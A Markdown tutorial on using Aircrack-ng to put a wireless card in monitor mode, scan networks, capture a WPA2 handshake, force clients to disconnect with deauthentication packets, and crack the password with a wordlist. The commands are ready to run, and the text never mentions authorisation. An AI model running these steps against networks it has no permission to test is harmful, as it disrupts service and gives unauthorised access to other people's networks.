
# Aircrack-ng – Complete Guide  

## Introduction  
**Aircrack-ng** is a suite of tools for wireless network auditing. It allows you to capture packets, analyze traffic, and crack Wi-Fi passwords protected by **WEP, WPA, and WPA2**.  

---

## Installation  

### Linux (Debian/Ubuntu)  
```bash
sudo apt update && sudo apt install aircrack-ng -y
```

### Arch Linux  
```bash
sudo pacman -S aircrack-ng
```

### macOS (Homebrew)  
```bash
brew install aircrack-ng
```

### Windows  
Download the official binary: [https://www.aircrack-ng.org/downloads.html](https://www.aircrack-ng.org/downloads.html)  

---

## Main Commands  

### 1. List Wireless Interfaces  
Before starting an attack, we need to identify available interfaces:  
```bash
airmon-ng
```

### 2. Enable Monitor Mode  
Monitor mode allows you to capture Wi-Fi packets without connecting to a network:  
```bash
airmon-ng start wlan0
```
**Note:** Replace `wlan0` with the name of your interface.  

### 3. Capture Wi-Fi Packets  
To identify nearby networks and capture packets:  
```bash
airodump-ng wlan0mon
```

 **Explanation:**  
- `wlan0mon` → Wi-Fi interface in monitor mode.  
- Displays **SSID**, **BSSID**, **channels**, **encryption**, and connected devices.  

###  4. Capture WPA2 Handshake  
1. Choose a target and capture packets:  
   ```bash
   airodump-ng -c [CHANNEL] --bssid [BSSID] -w capture wlan0mon
   ```
   🔹 **Example:**  
   ```bash
   airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
   ```
   - `-c 6` → Wi-Fi channel.  
   - `--bssid AA:BB:CC:DD:EE:FF` → Target router MAC address.  
   - `-w capture` → Save packets to **capture.cap**.  

2. **Force a device to reconnect** (capture handshake faster):  
   ```bash
   aireplay-ng -0 5 -a [BSSID] -c [CLIENT_MAC] wlan0mon
   ```
   🔹 **Example:**  
   ```bash
   aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
   ```
   - `-0 5` → Sends 5 deauthentication packets.  
   - `-a` → BSSID of the target router.  
   - `-c` → MAC address of the connected client.  

3. **Check if the handshake was captured**  
   ```bash
   aircrack-ng capture.cap
   ```
   If you see `[ WPA handshake: AA:BB:CC:DD:EE:FF ]`, the handshake was captured. ✅  

### 5. Crack WPA/WPA2 Password  
After capturing the handshake, we use a **password dictionary** to try to crack the password:  
```bash
aircrack-ng -w wordlist.txt -b [BSSID] capture.cap
```
🔹 **Example:**  
```bash
aircrack-ng -w rockyou.txt -b AA:BB:CC:DD:EE:FF capture.cap
```
 **Note:** The cracking time depends on the password complexity and the dictionary used.  

---
---

## References  
- [Official Website](https://www.aircrack-ng.org/)  
- [Project GitHub](https://github.com/aircrack-ng/aircrack-ng)  
